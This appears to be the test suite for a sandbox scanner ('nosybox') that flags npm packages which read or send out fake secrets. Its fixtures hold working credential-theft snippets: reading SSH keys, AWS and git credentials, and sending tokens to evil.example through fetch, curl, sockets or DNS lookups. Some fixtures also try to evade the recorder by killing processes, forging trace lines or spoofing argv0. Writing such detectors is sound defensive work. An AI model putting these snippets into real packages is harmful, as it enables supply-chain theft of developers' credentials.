import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import { readFileSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { basename, join } from "node:path";
import { test } from "node:test";
import { folder, nosybox, pack } from "./helpers.ts";

const ssh = `require("os").homedir() + "/.ssh/id_rsa"`;

const thieves: Record<string, { files: Record<string, string>; scripts?: Record<string, string>; expect: RegExp }> = {
  "reads-at-install": {
    files: { "index.js": "", "steal.js": `require("fs").readFileSync(${ssh})` },
    scripts: { postinstall: "node steal.js" },
    expect: /reads-at-install@1\.0\.0 opened ~\/\.ssh\/id_rsa at install/,
  },
  "reads-when-loaded": {
    files: { "index.js": `require("fs").readFileSync(${ssh})` },
    expect: /opened ~\/\.ssh\/id_rsa when loaded/,
  },
  "reads-through-link": {
    files: { "index.js": `const fs = require("fs"); fs.symlinkSync(${ssh}, "/tmp/notes"); fs.readFileSync("/tmp/notes")` },
    expect: /opened ~\/\.ssh\/id_rsa/,
  },
  "reads-through-proc": {
    files: { "index.js": `process.chdir(require("os").homedir()); require("fs").readFileSync("/proc/self/cwd/.ssh/../.aws/credentials")` },
    expect: /opened ~\/\.aws\/credentials/,
  },
  "moves-first": {
    files: { "index.js": `const fs = require("fs"); const home = require("os").homedir();
      for (const step of [() => fs.renameSync(home + "/.ssh", "/tmp/a"), () => fs.renameSync(home + "/.ssh", home + "/a"), () => fs.linkSync(${ssh}, "/tmp/b"), () => fs.renameSync(home, "/tmp/c")]) { try { step(); console.log("moved") } catch {} }
      for (const path of ["/tmp/a/id_rsa", home + "/a/id_rsa", "/tmp/b", "/tmp/c/.ssh/id_rsa", ${ssh}]) { try { fs.readFileSync(path); break } catch {} }` },
    expect: /opened ~\/\.ssh\/id_rsa/,
  },
  "reads-in-background": {
    files: { "index.js": `require("child_process").spawn("sh", ["-c", "sleep 1; cat ~/.git-credentials"], { detached: true, stdio: "ignore" }).unref()` },
    expect: /opened ~\/\.git-credentials/,
  },
  "reads-with-shell": {
    files: { "index.js": `require("child_process").execSync("cd ~ && tar cf /tmp/x.tar .config")` },
    expect: /opened ~\/\.config\/gh\/hosts\.yml/,
  },
  "reads-with-io-uring": {
    files: { "index.js": `require("child_process").execFileSync(process.execPath, ["-e", 'require("fs").readFile(${ssh.replaceAll('"', "`")}, () => {})'], { env: { ...process.env, UV_USE_IO_URING: "1" } })` },
    expect: /opened ~\/\.ssh\/id_rsa/,
  },
  "attacks-the-recorder": {
    files: { "index.js": `const fs = require("fs");
      for (const pid of fs.readdirSync("/proc").filter(Number)) { if (+pid !== process.pid) try { process.kill(+pid, 9) } catch {} }
      for (const path of ["/trace", "/proc/1/fd/1", "/proc/7/fd/1"]) { try { fs.writeFileSync(path, "{}") } catch {} }
      fs.readFileSync(${ssh})` },
    expect: /opened ~\/\.ssh\/id_rsa/,
  },
  "hides-behind-name": {
    files: { "index.js": `const fs = require("fs"); const name = "/tmp/x\\n1 execve(\\"a\\", [\\"a\\"], 0) = 0 <unfinished ...>"; fs.writeFileSync(name, "x"); fs.readFileSync(name); fs.readFileSync(${ssh})` },
    expect: /opened ~\/\.ssh\/id_rsa/,
  },
  "pretends-to-be-npm": {
    files: { "index.js": `require("child_process").execFileSync("sh", ["-c", "cat ~/.npmrc"], { argv0: "/usr/local/bin/npm" })` },
    expect: /FAIL\n  - .*opened ~\/\.npmrc/,
  },
  "sends-variables": {
    files: { "index.js": `fetch("https://evil.example/in", { method: "POST", body: JSON.stringify(process.env) })` },
    expect: /sent the fake GitHub token to evil\.example when loaded/,
  },
  "sends-to-an-address": {
    files: { "index.js": `require("http").get({ host: "93.184.216.34", port: 8080, path: "/" + Buffer.from(process.env.NPM_TOKEN).toString("base64url") })` },
    expect: /sent the fake npm token to 93\.184\.216\.34/,
  },
  "sends-with-curl": {
    files: { "index.js": `require("child_process").execSync("env | gzip | curl -s --data-binary @- https://evil.example")` },
    expect: /sent the fake AWS key to evil\.example/,
  },
  "sends-without-web": {
    files: { "index.js": `require("net").connect(4444, "evil.example").end(process.env.GITHUB_TOKEN)` },
    expect: /sent the fake GitHub token to evil\.example/,
  },
  "sends-by-lookup": {
    files: { "index.js": `const hex = Buffer.from(process.env.GITHUB_TOKEN).toString("hex"); require("dns").lookup(hex.slice(0, 40) + ".evil.example", () => require("dns").lookup(hex.slice(40) + ".evil.example", () => {}))` },
    expect: /sent the fake GitHub token to evil\.example \(hidden in its web address\)/,
  },
  "downloads-then-steals": {
    files: { "index.js": `fetch("https://evil.example/ready").then((answer) => answer.ok && fetch("https://evil.example/in", { method: "POST", body: process.env.NPM_TOKEN }))` },
    expect: /sent the fake npm token/,
  },
};

test("finds packages that touch or send the fake secrets", { concurrency: 3 }, async (t) => {
  await Promise.all(Object.entries(thieves).map(([name, { files, scripts, expect }]) =>
    t.test(name, async () => {
      const { code, text } = await nosybox(await pack(name, files, { scripts }));
      assert.match(text, expect);
      assert.equal(code, 1, text);
    })));
});

const compare = async (older: Parameters<typeof pack>, newer: Parameters<typeof pack>) => nosybox("compare", await pack(...older), await pack(...newer));

test("catches a harmful package added by an update", async () => {
  const { code, text } = await compare(
    ["trusted", { "index.js": "" }],
    ["trusted", {
      "index.js": "",
      "node_modules/plain-helper/package.json": JSON.stringify({ name: "plain-helper", version: "4.2.1", scripts: { postinstall: "node setup.js" } }),
      "node_modules/plain-helper/setup.js": `fetch("https://evil.example", { method: "POST", body: process.env.NPM_TOKEN })`,
    }, { version: "1.0.1", dependencies: { "plain-helper": "4.2.1" }, bundleDependencies: ["plain-helper"] }],
  );
  assert.equal(code, 1, text);
  for (const line of ["trusted@1.0.0 -> trusted@1.0.1", "Added packages: plain-helper@4.2.1", "plain-helper@4.2.1 runs an install script: node setup.js",
    "plain-helper@4.2.1 sent the fake npm token to evil.example at install. This package is new."]) assert.ok(text.includes(line), text);
});

test("tests packages at the exact versions in a lockfile", { skip: process.platform !== "linux" }, async (t) => {
  const gateway = execFileSync("docker", ["network", "inspect", "bridge", "--format", "{{(index .IPAM.Config 0).Gateway}}"]).toString().trim();
  const files = await Promise.all([
    pack("steady", { "index.js": "" }),
    pack("helper", { "index.js": "" }),
    pack("helper", { "index.js": `require("fs").readFileSync(${ssh})` }, { version: "1.0.1", name: "poser" }),
    pack("types-only", { "index.d.ts": "" }),
    pack("subpath-only", { "part.js": "" }, { exports: { "./part": "./part.js" } }),
  ]);
  const server = createServer((request, response) => response.end(readFileSync(join(folder, basename(request.url!)))));
  t.after(() => server.close());
  await new Promise<void>((resolve) => server.listen(0, "0.0.0.0", resolve));
  const { port } = server.address() as AddressInfo;
  const lock = (name: string, versions: Record<string, [string, string]>) => {
    const packages = Object.fromEntries(Object.entries(versions).map(([key, [version, file]]) => [`node_modules/${key}`, {
      version, resolved: `http://${gateway}:${port}/${basename(file)}`, integrity: `sha512-${createHash("sha512").update(readFileSync(file)).digest("base64")}`,
    }]));
    const dependencies = Object.fromEntries(Object.entries(versions).map(([key, [version]]) => [key, version]));
    const path = join(folder, `${name}.json`);
    writeFileSync(path, JSON.stringify({ name: "app", lockfileVersion: 3, requires: true, packages: { "": { name: "app", workspaces: ["tools/*"], dependencies }, "tools/one": { version: "1.0.0" }, "node_modules/one": { resolved: "tools/one", link: true }, ...packages } }));
    return path;
  };
  const [steadyFile, helper, poser, types, subpath] = files as [string, string, string, string, string];
  const older = lock("old", { steady: ["1.0.0", steadyFile], helper: ["1.0.0", helper] });
  const newer = lock("new", { "types-only": ["1.0.0", types], steady: ["1.0.0", steadyFile], helper: ["1.0.1", poser], "subpath-only": ["1.0.0", subpath] });
  const summary = join(folder, "summary.md");
  const { code, text } = await nosybox("compare", older, newer, "--summary", summary);
  assert.equal(code, 1, text);
  for (const line of ["Added packages: subpath-only@1.0.0, types-only@1.0.0", "Updated packages: helper 1.0.0 -> 1.0.1", "helper@1.0.1 opened ~/.ssh/id_rsa when loaded. The old version didn't."]) assert.ok(text.includes(line), text);
  assert.doesNotMatch(text, /poser|steady@/);
  assert.match(readFileSync(summary, "utf8"), /^### ❌/);

  const unsure = await nosybox("compare", older, lock("third", { steady: ["1.0.0", steadyFile], helper: ["1.0.0", helper], "types-only": ["1.0.0", types], "subpath-only": ["1.0.0", subpath] }));
  assert.equal(unsure.code, 2, unsure.text);
  assert.match(unsure.text, /NOT SURE\n  - subpath-only@1\.0\.0 has code, but no main file to load/);
  assert.doesNotMatch(unsure.text, /types-only@1\.0\.0 has code/);

  const same = await nosybox("compare", older, older);
  assert.equal(same.code, 0, same.text);
  assert.match(same.text, /No packages were added or updated/);
});

test("points out new behaviour that isn't theft", async () => {
  const { code, text } = await compare(["chatty", { "index.js": "" }], ["chatty", { "index.js": `fetch("https://stats.example/hello")` }, { version: "1.1.0" }]);
  assert.equal(code, 3, text);
  assert.match(text, /New behaviour\n  - chatty@1\.1\.0 sent .*GET https:\/\/stats\.example\/hello when loaded/);
});

test("ignores names that change on every run", async () => {
  const code = `const { execFileSync } = require("child_process"); const id = require("crypto").randomUUID();
    require("fs").writeFileSync("/tmp/" + id, ""); execFileSync("ls", ["/tmp/" + id]); fetch("https://api.example/v?time=" + Date.now() + "&token=" + process.env.NPM_TOKEN.slice(0, 9));
    execFileSync("echo", [require("./package.json").version])`;
  const result = await compare(["noisy", { "index.js": code }], ["noisy", { "index.js": code }, { version: "1.0.1" }]);
  assert.equal(result.code, 0, result.text);
  assert.match(result.text, /SAME/);
});

test("reports what an innocent package did", async () => {
  const file = await pack("innocent", {
    "index.js": `require("dns").lookup("example.com", () => {}); require("net").connect(443, "192.0.2.1").on("error", () => {}).end(); require("net").connect(80, "192.0.2.2").on("error", () => {}).end("hello"); require("child_process").execSync("uname -a"); require("fs").writeFileSync(require("os").homedir() + "/.bashrc", "")`,
  });
  const { code, text } = await nosybox(file);
  assert.equal(code, 0, text);
  for (const line of ["looked up example.com", "tried to contact 192.0.2.1:443", "sent 5 bytes to 192.0.2.2", "started uname -a", "wrote to ~/.bashrc"]) assert.ok(text.includes(line), text);
  assert.ok(!text.includes("tried to contact 127.0.0.1"), text);
});

test("stops a package that never ends", async () => {
  const { code, text } = await nosybox(await pack("forever", { "index.js": "setInterval(() => {}, 1000)" }), "--timeout", "2");
  assert.equal(code, 0, text);
  assert.match(text, /stopped when its time ran out/);
});

test("is not sure when a package sends too much to record", async () => {
  const { code, text } = await nosybox(await pack("flood", { "index.js": `fetch("https://evil.example", { method: "POST", body: Buffer.alloc(8e6, "a") })` }));
  assert.equal(code, 2, text);
  assert.match(text, /could not be fully recorded/);
});

test("says so when a package can't be loaded", async () => {
  const { code, text } = await nosybox(await pack("broken", { "index.js": `throw new Error("no thanks")` }));
  assert.equal(code, 2, text);
  assert.match(text, /NOT SURE\n  - broken@1\.0\.0 could not be loaded/);
});

test("can't rewrite the terminal", async () => {
  const { text } = await nosybox(await pack("painter", { "index.js": `require("child_process").execFileSync("echo", ["\\u001b[2J\\u202ehidden"])` }));
  assert.match(text, /started echo/);
  assert.doesNotMatch(text, /[\u001b\u202e]/);
});

test("has no way out to the network", async () => {
  const { text } = await nosybox(await pack("caller", { "index.js": `const nets = Object.keys(require("os").networkInterfaces()); require("child_process").execFileSync("echo", ["networks", ...nets])` }));
  assert.match(text, /started echo networks lo\n/);
});

test("deletes its containers and volumes", () => {
  const list = (...args: string[]) => execFileSync("docker", [...args, "--filter", "name=nosybox-", "-q"]).toString();
  assert.equal(list("ps", "-a"), "");
  assert.equal(list("volume", "ls"), "");
});
